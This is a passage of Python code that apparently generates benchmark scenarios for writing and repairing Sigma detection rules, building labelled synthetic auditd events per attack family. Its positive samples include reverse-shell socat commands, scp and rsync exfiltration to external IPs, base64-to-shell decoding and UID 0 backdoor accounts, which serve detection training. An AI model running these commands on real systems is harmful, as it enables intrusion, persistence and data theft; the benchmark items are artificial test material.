        exclude_cmd_tokens=[excl_dom],
        key_name="remote_fetch",
    )


def _la_eval_systemd_drop(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="Systemd Service Unit Installed from Writable Path",
        summary="Detect cp or mv placing .service files from /tmp/ or /home/ into /etc/systemd/system/ for persistence.",
        exes=[("/usr/bin/cp", "cp"), ("/usr/bin/mv", "mv")],
        cmd_variants=[
            ("cp /tmp/sync-agent.service /etc/systemd/system/sync-agent.service", "/tmp"),
            ("mv /home/alice/diag.service /etc/systemd/system/diag.service", "/home/alice"),
            ("cp /tmp/healthd.service /etc/systemd/system/", "/home/bob"),
            ("mv /home/carol/metrics.service /etc/systemd/system/metrics.service", "/home/carol"),
            ("cp /home/dave/cache.service /etc/systemd/system/cache.service", "/home/dave"),
            ("mv /tmp/helper.service /etc/systemd/system/", "/tmp"),
        ],
        req_cmd_groups=[
            ("all", ["/etc/systemd/system/", ".service"]),
            ("any", ["/tmp/", "/home/"]),
        ],
        benign_cmds=[
            "cp /usr/lib/systemd/system/nginx.service /etc/systemd/system/nginx.service",
            "mv /home/alice/draft.txt /home/alice/final.txt",
            "cp /tmp/config.yaml /home/bob/config.yaml",
        ],
        exclude_parents=["/usr/bin/dpkg", "/usr/bin/rpm"],
        key_name="systemd_persist",
    )


def _la_eval_auditctl(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="Linux Audit Rules Cleared or Disabled via Auditctl",
        summary="Detect auditctl deleting all loaded rules (-D) or disabling audit logging (-e 0).",
        exes=[("/usr/sbin/auditctl", "auditctl")],
        cmd_variants=[
            ("auditctl -D", "/root"),
            ("auditctl -e 0", "/tmp"),
            ("auditctl -D -k all", "/home/alice"),
            ("auditctl -e 0 -f 0", "/root"),
            ("auditctl -D", "/home/bob"),
            ("auditctl -e 0", "/home/carol"),
        ],
        req_cmd_groups=[("any", ["-D", "-e 0"])],
        benign_cmds=[
            "auditctl -l",
            "auditctl -s",
            "auditctl -a always,exit -F arch=b64 -S execve",
        ],
        exclude_parents=["/usr/local/sbin/audit-maint"],
        key_name="audit_tamper",
    )


def _la_eval_gcore(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="Process Memory Dumping via Gcore or GDB into Temporary Path",
        summary="Detect gcore or gdb dumping process memory into /tmp/ or /var/tmp/ for credential extraction.",
        exes=[("/usr/bin/gcore", "gcore"), ("/usr/bin/gdb", "gdb")],
        cmd_variants=[
            ("gcore -o /tmp/sshd.core 1422", "/tmp"),
            ("gdb -batch -ex 'dump memory /tmp/mem.bin 0x400000 0x450000' -p 912", "/tmp"),
            ("gcore -o /var/tmp/proc.dump 2011", "/var/tmp"),
            ("gdb -batch -ex 'gcore /tmp/auth.core' -p 844", "/home/alice"),
            ("gcore -o /tmp/cred.core 1104", "/home/bob"),
            ("gdb -batch -ex 'dump memory /var/tmp/heap.dmp 0x600000 0x680000' -p 1301", "/var/tmp"),
        ],
        req_cmd_groups=[("any", ["gcore", "dump memory"]), ("any", ["/tmp/", "/var/tmp/"])],
        benign_cmds=[
            "gdb --version",
            "gdb -batch -ex 'bt' /usr/bin/myapp /var/crash/core.12",
            "gcore -o /opt/dev-debug/app.core 3001",
        ],
        exclude_cwds=["/opt/dev-debug"],
        key_name="mem_dump",
    )


def _la_eval_scp_exfil(rng: random.Random) -> ScenarioBlueprint:
    excl_ip = "198.51.100.250"
    ip1, ip2 = "192.0.2.44", "203.0.113.77"
    return _make_la_family(
        rng,
        title="SCP Archive Exfiltration to External IP",
        summary="Detect scp transferring compressed archives or SQL dumps directly to external IP addresses.",
        exes=[("/usr/bin/scp", "scp")],
        cmd_variants=[
            (f"scp /tmp/db_export.sql ops@{ip1}:/uploads/", "/tmp"),
            (f"scp /home/alice/backup.tar.gz user@{ip2}:/data/", "/home/alice"),
            (f"scp /var/tmp/finance.zip drop@{ip1}:/in/", "/var/tmp"),
            (f"scp -P 2222 /tmp/logs.tar.gz stage@{ip2}:/tmp/", "/tmp"),
            (f"scp /home/bob/customers.sql user@{ip1}:/out/", "/home/bob"),
            (f"scp /tmp/bundle.zip sync@{ip2}:/store/", "/tmp"),
        ],
        req_cmd_groups=[
            ("any", [".tar.gz", ".zip", ".sql"]),
            ("any", ["192.0.2.", "198.51.100.", "203.0.113."]),
        ],
        benign_cmds=[
            "scp /home/alice/report.tar.gz alice@10.10.2.15:/srv/reports/",
            "scp /home/bob/readme.md bob@192.0.2.44:/home/bob/",
            "scp -o User=carol /home/carol/app.zip files01.corp.local:/deploy/",
        ],
        exclude_cwds=["/var/backups"],
        exclude_cmd_tokens=[excl_ip],
        key_name="exfil",
    )


def _la_eval_python_pty(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="Interactive PTY Shell Spawned via Python Inline Command",
        summary="Detect python3 invoked with -c using pty.spawn to upgrade a shell to an interactive PTY.",
        exes=[("/usr/bin/python3", "python3")],
        cmd_variants=[
            ("python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", "/tmp"),
            ("python3 -c 'import pty; pty.spawn(\"/bin/sh\")'", "/var/www"),
            ("python3 -c \"import pty; pty.spawn('/bin/bash')\"", "/home/alice"),
            ("python3 -c \"import pty; pty.spawn('/bin/sh')\"", "/dev/shm"),
            ("python3 -c 'import os,pty; pty.spawn(\"/bin/bash\")'", "/tmp"),
            ("python3 -c 'import pty; pty.spawn(\"/bin/sh\")'", "/home/bob"),
        ],
        req_cmd_groups=[
            ("all", ["-c", "pty.spawn"]),
            ("any", ["/bin/sh", "/bin/bash"]),
        ],
        benign_cmds=[
            "python3 -c 'import json; print(json.dumps({}))'",
            "python3 /opt/app/server.py --port 8000",
            "python3 -m pytest tests/",
        ],
        exclude_cwds=["/opt/ci-tests"],
        key_name="pty_spawn",
    )


def _la_eval_find_suid(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="SUID Binary Discovery via Find",
        summary="Detect find scanning the filesystem for SUID binaries as a privilege escalation reconnaissance step.",
        exes=[("/usr/bin/find", "find")],
        cmd_variants=[
            ("find / -perm -4000 -type f", "/home/alice"),
            ("find /usr -perm /4000 -ls", "/tmp"),
            ("find / -perm -u=s -type f", "/home/bob"),
            ("find /bin -perm -4000", "/home/carol"),
            ("find / -user root -perm /4000", "/var/tmp"),
            ("find / -perm -u=s 2>/dev/null", "/home/dave"),
        ],
        req_cmd_groups=[("any", ["-perm -4000", "-perm /4000", "-perm -u=s"])],
        benign_cmds=[
            "find /var/log -name '*.log' -mtime +7",
            "find /home/alice/src -type f -name '*.py'",
            "find /tmp -maxdepth 1 -type f",
        ],
        exclude_cwds=["/opt/compliance"],
        exclude_root_auid0=True,
        key_name="suid_enum",
    )


def _la_fresh_ld_preload(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice((["/tmp/", "/dev/shm/"], ["/tmp/", "/var/tmp/"]))
    d1, d2 = dirs[0], dirs[1]
    return _make_la_family(
        rng,
        title="LD_PRELOAD Shared Library Injection from Temporary Path",
        summary="Detect shell invocations setting LD_PRELOAD to shared libraries located in temporary writable directories.",
        exes=[("/usr/bin/sh", "sh"), ("/usr/bin/bash", "bash")],
        cmd_variants=[
            (f"bash -c 'LD_PRELOAD={d1}hook.so /usr/bin/id'", "/tmp"),
            (f"sh -c 'LD_PRELOAD={d2}inject.so /usr/bin/ls'", "/home/alice"),
            (f"bash -c 'export LD_PRELOAD={d1}mod.so; /usr/bin/env'", "/home/bob"),
            (f"sh -c 'LD_PRELOAD={d2}override.so /usr/bin/ps'", "/home/carol"),
            (f"bash -c 'LD_PRELOAD={d1}libshim.so /usr/bin/whoami'", "/tmp"),
            (f"sh -c 'LD_PRELOAD={d2}wrap.so /usr/bin/date'", "/home/dave"),
        ],
        req_cmd_groups=[("all", ["LD_PRELOAD="]), ("any", dirs)],
        benign_cmds=[
            "bash -c 'LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2 /opt/app/worker'",
            "sh -c 'echo normal run'",
            "bash -c 'LD_LIBRARY_PATH=/opt/app/lib /opt/app/cli'",
        ],
        exclude_cwds=["/opt/asan-tests"],
        key_name="ld_preload",
    )


def _la_fresh_base64_decode(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="Base64 Encoded Payload Decoded to Shell or Temporary Path",
        summary="Detect shell invocations running base64 decode (-d or --decode) piped into a shell or written to /tmp/ or /dev/shm/.",
        exes=[("/usr/bin/bash", "bash"), ("/usr/bin/sh", "sh")],
        cmd_variants=[
            ("bash -c 'echo ZWNobyAx | base64 -d | sh'", "/home/alice"),
            ("sh -c 'echo d2hvYW1p | base64 --decode | bash'", "/tmp"),
            ("bash -c 'base64 -d /home/bob/blob.txt > /tmp/stage.sh'", "/home/bob"),
            ("sh -c 'base64 --decode /home/carol/dat.b64 > /dev/shm/run.bin'", "/home/carol"),
            ("bash -c 'echo aWQK | base64 -d | bash'", "/var/tmp"),
            ("sh -c 'base64 -d /tmp/in.b64 > /tmp/out.elf'", "/tmp"),
        ],
        req_cmd_groups=[
            ("all", ["base64"]),
            ("any", [" -d", " --decode"]),
            ("any", ["| sh", "| bash", "/tmp/", "/dev/shm/"]),
        ],
        benign_cmds=[
            "bash -c 'base64 /home/alice/cert.pem > /home/alice/cert.b64'",
            "sh -c 'base64 -d /home/bob/token.b64 > /home/bob/token.txt'",
            "bash -c 'base64 --version'",
        ],
        exclude_cwds=["/srv/ci-runner"],
        key_name="obfuscation",
    )


def _la_fresh_chattr(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="Immutable File Attribute Set on System Path via Chattr",
        summary="Detect chattr setting the immutable attribute (+i) on files inside /etc/, /usr/local/bin/, or /var/spool/cron/.",
        exes=[("/usr/bin/chattr", "chattr")],
        cmd_variants=[
            ("chattr +i /etc/ld.so.preload", "/root"),
            ("chattr +i /usr/local/bin/sync-helper", "/tmp"),
            ("chattr +i /var/spool/cron/crontabs/root", "/root"),
            ("chattr +i /etc/ssh/sshd_config", "/home/alice"),
            ("chattr +i /usr/local/bin/diagd", "/home/bob"),
            ("chattr +i /etc/cron.d/persist", "/tmp"),
        ],
        req_cmd_groups=[
            ("all", ["+i"]),
            ("any", ["/etc/", "/usr/local/bin/", "/var/spool/cron/"]),
        ],
        benign_cmds=[
            "chattr -i /etc/resolv.conf",
            "chattr +a /var/log/audit/custom.log",
            "chattr +i /home/alice/archive/lock.txt",
        ],
        exclude_parents=["/usr/local/sbin/harden.sh"],
        exclude_root_auid0=True,
        key_name="immutable_persist",
    )


def _la_fresh_socat(rng: random.Random) -> ScenarioBlueprint:
    ip1, ip2 = _rand_ext_ip(rng), _rand_ext_ip(rng)
    return _make_la_family(
        rng,
        title="Socat Interactive Command Tunnel",
        summary="Detect socat connecting command execution (EXEC:) to outbound TCP or OPENSSL endpoints.",
        exes=[("/usr/bin/socat", "socat")],
        cmd_variants=[
            (f"socat TCP:{ip1}:4444 EXEC:/bin/bash,pty,stderr", "/tmp"),
            (f"socat OPENSSL:{ip2}:443,verify=0 EXEC:/bin/sh", "/home/alice"),
            (f"socat TCP:{ip2}:8443 EXEC:/bin/sh,pty", "/var/tmp"),
            (f"socat OPENSSL:{ip1}:8443,verify=0 EXEC:/bin/bash", "/home/bob"),
            (f"socat TCP:{ip1}:9001 EXEC:/bin/bash", "/dev/shm"),
            (f"socat OPENSSL:{ip2}:443 EXEC:/bin/sh,stderr", "/tmp"),
        ],
        req_cmd_groups=[("all", ["EXEC:"]), ("any", ["TCP:", "OPENSSL:"])],
        benign_cmds=[
            "socat -V",
            "socat TCP-LISTEN:8080,fork TCP:10.10.1.20:80",
            "socat UNIX-CONNECT:/var/run/app.sock -",
        ],
        exclude_cmd_tokens=["127.0.0.1"],
        key_name="c2_tunnel",
    )


def _la_fresh_rsync_exfil(rng: random.Random) -> ScenarioBlueprint:
    ip1, ip2 = "192.0.2.88", "203.0.113.91"
    return _make_la_family(
        rng,
        title="Rsync Data Transfer to External IP Address",
        summary="Detect rsync copying directories or files directly to external RFC 5737 IP addresses.",
        exes=[("/usr/bin/rsync", "rsync")],
        cmd_variants=[
            (f"rsync -avz /etc/ ops@{ip1}:/drop/etc/", "/home/alice"),
            (f"rsync -az /home/finance/ sync@{ip2}:/in/fin/", "/home/bob"),
            (f"rsync -av /var/log/ drop@{ip1}:/logs/", "/tmp"),
            (f"rsync -avz /srv/docs/ user@{ip2}:/store/", "/home/carol"),
            (f"rsync -az /home/alice/keys/ ops@{ip1}:/keys/", "/home/alice"),
            (f"rsync -av /opt/exports/ stage@{ip2}:/out/", "/tmp"),
        ],
        req_cmd_groups=[("any", ["192.0.2.", "198.51.100.", "203.0.113."])],
        benign_cmds=[
            "rsync -avz /srv/data/ backup@10.10.5.10:/backups/data/",
            "rsync -av /home/alice/src/ /home/alice/src_bak/",
            "rsync --version",
        ],
        exclude_cwds=["/srv/mirror-sync"],
        key_name="exfil",
    )


def _la_fresh_useradd_uid0(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="Privileged Backdoor Account Created via Useradd or Usermod",
        summary="Detect useradd or usermod creating a UID 0 duplicate account (-o -u 0) or adding users to sudo/wheel groups outside provisioning tools.",
        exes=[("/usr/sbin/useradd", "useradd"), ("/usr/sbin/usermod", "usermod")],
        cmd_variants=[
            ("useradd -o -u 0 -g 0 -M -d /root -s /bin/bash svc_hid", "/root"),
            ("usermod -aG sudo alice", "/home/alice"),
            ("usermod -aG wheel bob", "/tmp"),
            ("useradd -o -u 0 -s /bin/sh maint_tmp", "/tmp"),
            ("useradd -m -G sudo backup_ops", "/root"),
            ("usermod -o -u 0 carol", "/root"),
        ],
        req_cmd_groups=[("any", ["-u 0", "sudo", "wheel"])],
        benign_cmds=[
            "useradd -m -s /bin/bash newdev",
            "usermod -aG docker alice",
            "usermod -L departed_user",
        ],
        exclude_parents=["/usr/bin/cloud-init", "/usr/bin/ansible-playbook"],
        key_name="account_persist",
    )


# ---------------------------------------------------------------------------
# Family registry (40 train, 28 eval, 24 fresh = 92 disjoint families)
# ---------------------------------------------------------------------------


_ALL_FAMILIES: tuple[FamilySpec, ...] = (
    # --- Train: windows_process_creation (10) ---
    FamilySpec(
        "wpc_certutil_remote_fetch", "train", "command_and_control", "windows_process_creation", _wpc_train_certutil
    ),
    FamilySpec(
        "wpc_schtasks_user_persistence", "train", "persistence", "windows_process_creation", _wpc_train_schtasks
    ),
    FamilySpec(
        "wpc_powershell_encoded_office_parent", "train", "execution", "windows_process_creation", _wpc_train_ps_office
    ),
    FamilySpec(
        "wpc_vssadmin_shadow_delete", "train", "defense_evasion", "windows_process_creation", _wpc_train_vssadmin
    ),
    FamilySpec(
        "wpc_net_localgroup_admin_add",
        "train",
        "privilege_escalation",
        "windows_process_creation",
        _wpc_train_net_admin,
    ),
    FamilySpec("wpc_rundll32_temp_exec", "train", "defense_evasion", "windows_process_creation", _wpc_train_rundll32),
    FamilySpec(
        "wpc_wmic_remote_process_call", "train", "lateral_movement", "windows_process_creation", _wpc_train_wmic_remote
    ),
    FamilySpec("wpc_reg_save_sam_hive", "train", "credential_access", "windows_process_creation", _wpc_train_reg_save),
    FamilySpec("wpc_nltest_domain_trust_enum", "train", "discovery", "windows_process_creation", _wpc_train_nltest),
    FamilySpec("wpc_tar_archive_staging", "train", "collection", "windows_process_creation", _wpc_train_tar_staging),
    # --- Train: windows_network_connection (10) ---
    FamilySpec(
        "wnc_powershell_external_highport",
        "train",
        "command_and_control",
        "windows_network_connection",
        _wnc_train_ps_highport,
    ),
    FamilySpec(
        "wnc_certutil_outbound_http",
        "train",
        "command_and_control",
        "windows_network_connection",
        _wnc_train_certutil_http,
    ),
    FamilySpec(
        "wnc_smb_lateral_workstation",
        "train",
        "lateral_movement",
        "windows_network_connection",
        _wnc_train_smb_lateral,
    ),
    FamilySpec(
        "wnc_rdp_nonstandard_tool", "train", "lateral_movement", "windows_network_connection", _wnc_train_rdp_nonstd
    ),
    FamilySpec("wnc_ftp_exfil_cli", "train", "exfiltration", "windows_network_connection", _wnc_train_ftp_exfil),
    FamilySpec(
        "wnc_wscript_external_web",
        "train",
        "command_and_control",
        "windows_network_connection",
        _wnc_train_wscript_web,
    ),
    FamilySpec(
        "wnc_rundll32_outbound_net", "train", "defense_evasion", "windows_network_connection", _wnc_train_rundll32_net
    ),
    FamilySpec(
        "wnc_winrm_lateral_shell", "train", "lateral_movement", "windows_network_connection", _wnc_train_winrm_lateral
    ),
    FamilySpec(
        "wnc_dns_tunnel_unusual_proc", "train", "exfiltration", "windows_network_connection", _wnc_train_dns_tunnel
    ),
    FamilySpec(
        "wnc_ssh_outbound_windows",
        "train",
        "command_and_control",
        "windows_network_connection",
        _wnc_train_ssh_external,
    ),
    # --- Train: windows_registry_set (10) ---
    FamilySpec("wrs_run_key_temp_persistence", "train", "persistence", "windows_registry_set", _wrs_train_run_key),
    FamilySpec("wrs_ifeo_debugger_hijack", "train", "persistence", "windows_registry_set", _wrs_train_ifeo),
    FamilySpec(
        "wrs_defender_realtime_disable", "train", "defense_evasion", "windows_registry_set", _wrs_train_defender
    ),
    FamilySpec("wrs_wdigest_cleartext_cred", "train", "credential_access", "windows_registry_set", _wrs_train_wdigest),
    FamilySpec("wrs_winlogon_shell_modify", "train", "persistence", "windows_registry_set", _wrs_train_winlogon),
    FamilySpec(
        "wrs_uac_consent_disable", "train", "privilege_escalation", "windows_registry_set", _wrs_train_uac_disable
    ),
    FamilySpec("wrs_rdp_enable_fdeny", "train", "lateral_movement", "windows_registry_set", _wrs_train_rdp_enable),
    FamilySpec(
        "wrs_lsa_security_packages", "train", "credential_access", "windows_registry_set", _wrs_train_lsa_packages
    ),
    FamilySpec("wrs_appinit_dlls_inject", "train", "persistence", "windows_registry_set", _wrs_train_appinit),
    FamilySpec(
        "wrs_firewall_profile_disable", "train", "defense_evasion", "windows_registry_set", _wrs_train_firewall
    ),
    # --- Train: linux_auditd (10) ---
    FamilySpec("la_curl_pipe_shell", "train", "execution", "linux_auditd", _la_train_curl_pipe),
    FamilySpec("la_crontab_tmp_persistence", "train", "persistence", "linux_auditd", _la_train_crontab_tmp),
    FamilySpec("la_chmod_suid_escalation", "train", "privilege_escalation", "linux_auditd", _la_train_chmod_suid),
    FamilySpec("la_etc_shadow_read", "train", "credential_access", "linux_auditd", _la_train_shadow_read),
    FamilySpec("la_history_clear_evasion", "train", "defense_evasion", "linux_auditd", _la_train_history_clear),
    FamilySpec("la_ssh_authorized_keys_modify", "train", "persistence", "linux_auditd", _la_train_ssh_keys),
    FamilySpec("la_nc_reverse_shell", "train", "command_and_control", "linux_auditd", _la_train_nc_shell),
    FamilySpec("la_tar_etc_exfil_staging", "train", "collection", "linux_auditd", _la_train_tar_staging),
    FamilySpec("la_sudoers_tamper", "train", "privilege_escalation", "linux_auditd", _la_train_sudoers),
    FamilySpec("la_nmap_internal_discovery", "train", "discovery", "linux_auditd", _la_train_nmap),
    # --- Eval: windows_process_creation (7) ---
    FamilySpec("wpc_mshta_remote_script", "eval", "execution", "windows_process_creation", _wpc_eval_mshta),
    FamilySpec(
        "wpc_bitsadmin_transfer_job", "eval", "command_and_control", "windows_process_creation", _wpc_eval_bitsadmin
    ),
    FamilySpec("wpc_sc_create_binpath_temp", "eval", "persistence", "windows_process_creation", _wpc_eval_sc_create),
    FamilySpec("wpc_wevtutil_log_clear", "eval", "defense_evasion", "windows_process_creation", _wpc_eval_wevtutil),
    FamilySpec(
        "wpc_procdump_lsass_access", "eval", "credential_access", "windows_process_creation", _wpc_eval_procdump
    ),
    FamilySpec("wpc_psexec_remote_exec", "eval", "lateral_movement", "windows_process_creation", _wpc_eval_psexec),
    FamilySpec("wpc_whoami_priv_web_parent", "eval", "discovery", "windows_process_creation", _wpc_eval_whoami_web),
    # --- Eval: windows_network_connection (7) ---
    FamilySpec("wnc_mshta_external_http", "eval", "execution", "windows_network_connection", _wnc_eval_mshta_http),
    FamilySpec(
        "wnc_bitsadmin_external_transfer",
        "eval",
        "exfiltration",
        "windows_network_connection",
        _wnc_eval_bitsadmin_net,
    ),
    FamilySpec("wnc_curl_external_exfil", "eval", "exfiltration", "windows_network_connection", _wnc_eval_curl_custom),
    FamilySpec("wnc_ldap_enum_user_proc", "eval", "discovery", "windows_network_connection", _wnc_eval_ldap_script),
    FamilySpec(
        "wnc_telnet_outbound_cleartext", "eval", "lateral_movement", "windows_network_connection", _wnc_eval_telnet
    ),
    FamilySpec(
        "wnc_installutil_outbound_http", "eval", "defense_evasion", "windows_network_connection", _wnc_eval_installutil
    ),
    FamilySpec(
        "wnc_notepad_unexpected_net", "eval", "defense_evasion", "windows_network_connection", _wnc_eval_notepad_inject
    ),
    # --- Eval: windows_registry_set (7) ---
    FamilySpec("wrs_screensaver_hijack", "eval", "persistence", "windows_registry_set", _wrs_eval_screensaver),
    FamilySpec("wrs_print_monitor_persist", "eval", "persistence", "windows_registry_set", _wrs_eval_print_monitor),
    FamilySpec("wrs_amsi_provider_tamper", "eval", "defense_evasion", "windows_registry_set", _wrs_eval_amsi_tamper),
    FamilySpec(
        "wrs_office_vba_warnings_disable", "eval", "defense_evasion", "windows_registry_set", _wrs_eval_office_vba
    ),
    FamilySpec("wrs_netsh_helper_dll", "eval", "persistence", "windows_registry_set", _wrs_eval_netsh_helper),
    FamilySpec("wrs_safemode_network_boot", "eval", "defense_evasion", "windows_registry_set", _wrs_eval_safeboot),
    FamilySpec(
        "wrs_credential_guard_disable", "eval", "credential_access", "windows_registry_set", _wrs_eval_cred_guard
    ),
    # --- Eval: linux_auditd (7) ---
    FamilySpec("la_wget_tmp_exec", "eval", "execution", "linux_auditd", _la_eval_wget_tmp),
    FamilySpec("la_systemd_service_drop", "eval", "persistence", "linux_auditd", _la_eval_systemd_drop),
    FamilySpec("la_auditctl_disable_rules", "eval", "defense_evasion", "linux_auditd", _la_eval_auditctl),
    FamilySpec("la_gcore_process_dump", "eval", "credential_access", "linux_auditd", _la_eval_gcore),
    FamilySpec("la_scp_external_exfil", "eval", "exfiltration", "linux_auditd", _la_eval_scp_exfil),
    FamilySpec("la_python_pty_spawn", "eval", "execution", "linux_auditd", _la_eval_python_pty),
    FamilySpec("la_find_suid_discovery", "eval", "discovery", "linux_auditd", _la_eval_find_suid),
    # --- Fresh: windows_process_creation (6) ---
    FamilySpec(
        "wpc_regsvr32_scrobj_proxy", "fresh", "defense_evasion", "windows_process_creation", _wpc_fresh_regsvr32
    ),
    FamilySpec("wpc_forfiles_indirect_exec", "fresh", "execution", "windows_process_creation", _wpc_fresh_forfiles),
    FamilySpec(
        "wpc_bcdedit_recovery_disable", "fresh", "defense_evasion", "windows_process_creation", _wpc_fresh_bcdedit
    ),
    FamilySpec("wpc_ntdsutil_ifm_dump", "fresh", "credential_access", "windows_process_creation", _wpc_fresh_ntdsutil),
    FamilySpec("wpc_cmdkey_cred_enum", "fresh", "discovery", "windows_process_creation", _wpc_fresh_cmdkey),
    FamilySpec("wpc_makecab_staging_archive", "fresh", "collection", "windows_process_creation", _wpc_fresh_makecab),
    # --- Fresh: windows_network_connection (6) ---
    FamilySpec("wnc_hh_chm_external_fetch", "fresh", "execution", "windows_network_connection", _wnc_fresh_hh_chm),
    FamilySpec("wnc_certreq_external_post", "fresh", "exfiltration", "windows_network_connection", _wnc_fresh_certreq),
    FamilySpec("wnc_plink_ssh_tunnel", "fresh", "command_and_control", "windows_network_connection", _wnc_fresh_plink),
    FamilySpec(
        "wnc_mssql_non_client_conn", "fresh", "collection", "windows_network_connection", _wnc_fresh_mssql_unusual
    ),
    FamilySpec(
        "wnc_socks_proxy_temp_binary",
        "fresh",
        "command_and_control",
        "windows_network_connection",
        _wnc_fresh_socks_proxy,
    ),
    FamilySpec(
        "wnc_ntp_spoof_user_udp", "fresh", "command_and_control", "windows_network_connection", _wnc_fresh_ntp_user
    ),
    # --- Fresh: windows_registry_set (6) ---
    FamilySpec("wrs_com_inproc_hijack", "fresh", "persistence", "windows_registry_set", _wrs_fresh_com_hijack),
    FamilySpec(
        "wrs_userinit_mpr_logon_script", "fresh", "persistence", "windows_registry_set", _wrs_fresh_logon_script
    ),
    FamilySpec(
        "wrs_powershell_scriptblock_disable", "fresh", "defense_evasion", "windows_registry_set", _wrs_fresh_ps_logging
    ),
    FamilySpec("wrs_cmd_autorun_hijack", "fresh", "persistence", "windows_registry_set", _wrs_fresh_cmd_autorun),
    FamilySpec(
        "wrs_port_monitors_time_provider", "fresh", "persistence", "windows_registry_set", _wrs_fresh_time_provider
    ),
    FamilySpec(
        "wrs_smbv1_signing_disable", "fresh", "lateral_movement", "windows_registry_set", _wrs_fresh_smb_signing
    ),
    # --- Fresh: linux_auditd (6) ---
    FamilySpec("la_ld_preload_hijack", "fresh", "defense_evasion", "linux_auditd", _la_fresh_ld_preload),
    FamilySpec("la_base64_decode_shell", "fresh", "defense_evasion", "linux_auditd", _la_fresh_base64_decode),
    FamilySpec("la_chattr_immutable_persist", "fresh", "persistence", "linux_auditd", _la_fresh_chattr),
    FamilySpec("la_socat_exec_tunnel", "fresh", "command_and_control", "linux_auditd", _la_fresh_socat),
    FamilySpec("la_rsync_external_exfil", "fresh", "exfiltration", "linux_auditd", _la_fresh_rsync_exfil),
    FamilySpec("la_useradd_backdoor_uid0", "fresh", "persistence", "linux_auditd", _la_fresh_useradd_uid0),
)

_FAMILIES_BY_SPLIT: dict[str, tuple[FamilySpec, ...]] = {
    split_name: tuple(spec for spec in _ALL_FAMILIES if spec.split == split_name)
    for split_name in ("train", "eval", "fresh")
}

_BG_GENERATORS: dict[str, Callable[[random.Random, int], list[dict[str, Any]]]] = {
    "windows_process_creation": _bg_wpc,
    "windows_network_connection": _bg_wnc,
    "windows_registry_set": _bg_wrs,
    "linux_auditd": _bg_la,
}

TRAIN_FAMILY_IDS: frozenset[str] = frozenset(spec.family_id for spec in _FAMILIES_BY_SPLIT["train"])
EVAL_FAMILY_IDS: frozenset[str] = frozenset(spec.family_id for spec in _FAMILIES_BY_SPLIT["eval"])
FRESH_FAMILY_IDS: frozenset[str] = frozenset(spec.family_id for spec in _FAMILIES_BY_SPLIT["fresh"])


def generate_scenarios(
    split: str,
    seed: int = 42,
    count: int | None = None,
    include_oracle: bool = False,
    task_mode: str = "mixed",
) -> list[dict[str, Any]]:
    """Deterministically generate parametric defensive Sigma Authoring and Tuning/Repair scenarios."""
    if split not in _SPLIT_DEFAULTS:
        raise ValueError(f"Unknown split {split!r}; expected one of 'train', 'eval', 'fresh'.")
    if task_mode not in ("mixed", "author", "repair"):
        raise ValueError(f"Unknown task_mode {task_mode!r}; expected 'mixed', 'author', or 'repair'.")

    target_count = _SPLIT_DEFAULTS[split] if count is None else int(count)
    if target_count < 0:
        raise ValueError(f"count must be non-negative, got {target_count}")
    if target_count == 0:
        return []

    families = list(_FAMILIES_BY_SPLIT[split])
    rng = random.Random(seed * 1_000_003 + _SPLIT_SEED_OFFSET[split])

    # Build a balanced schedule by concatenating shuffled full permutations of the split's families.
    schedule: list[FamilySpec] = []
    while len(schedule) < target_count:
        batch = list(families)
        rng.shuffle(batch)
        schedule.extend(batch)
    schedule = schedule[:target_count]

    scenarios: list[dict[str, Any]] = []
    for idx, spec in enumerate(schedule):
        blueprint = spec.builder(rng)
        n_pos = len(blueprint.positives)
        n_hn = len(blueprint.hard_negatives)
        bg_low = max(16, 36 - n_pos - n_hn)
        bg_high = min(24, 46 - n_pos - n_hn)
        n_bg = rng.randint(bg_low, bg_high)

        bg_events = _BG_GENERATORS[spec.schema](rng, n_bg)
        combined = [dict(ev) for ev in blueprint.positives]
        combined.extend(dict(ev) for ev in blueprint.hard_negatives)
        combined.extend(dict(ev) for ev in bg_events)
        rng.shuffle(combined)

        schema_fields = SCHEMAS[spec.schema].field_names
        all_events: list[dict[str, Any]] = []
        for ev_idx, ev in enumerate(combined, start=1):
            row: dict[str, Any] = {
                "event_id": ev_idx,
                "label": int(ev["label"]),
                "hard_negative": bool(ev["hard_negative"]),
            }
            for fname in schema_fields:
                row[fname] = ev[fname]
            all_events.append(row)

        triage_samples, scored_events = split_triage_samples(all_events, spec.schema, rng)
        task_type = ("author" if idx % 2 == 0 else "repair") if task_mode == "mixed" else task_mode

        oracle_yaml = _render_oracle_yaml(
            title=blueprint.title,
            description=blueprint.description,
            schema_name=spec.schema,
            detection=blueprint.detection,
            level=blueprint.level,
            tactic=spec.tactic,
        )

        item: dict[str, Any] = {
            "scenario_id": f"{split}-{spec.family_id}-{idx:04d}",
            "split": split,
            "task_type": task_type,
            "family_id": spec.family_id,
            "tactic": spec.tactic,
            "schema": spec.schema,
            "title": blueprint.title,
            "description": blueprint.description,
            "requirements": list(blueprint.requirements),
            "triage_samples": triage_samples,
            "events": scored_events,
        }
        if task_type == "repair":
            repair_info = build_repair_variant(oracle_yaml, item, triage_samples, rng)
            item["broken_yaml"] = repair_info["broken_yaml"]
            item["flaw_kind"] = repair_info["flaw_kind"]
            item["flaw_summary"] = repair_info["flaw_summary"]
        if include_oracle:
            item["oracle_yaml"] = oracle_yaml
        scenarios.append(item)

    return scenarios
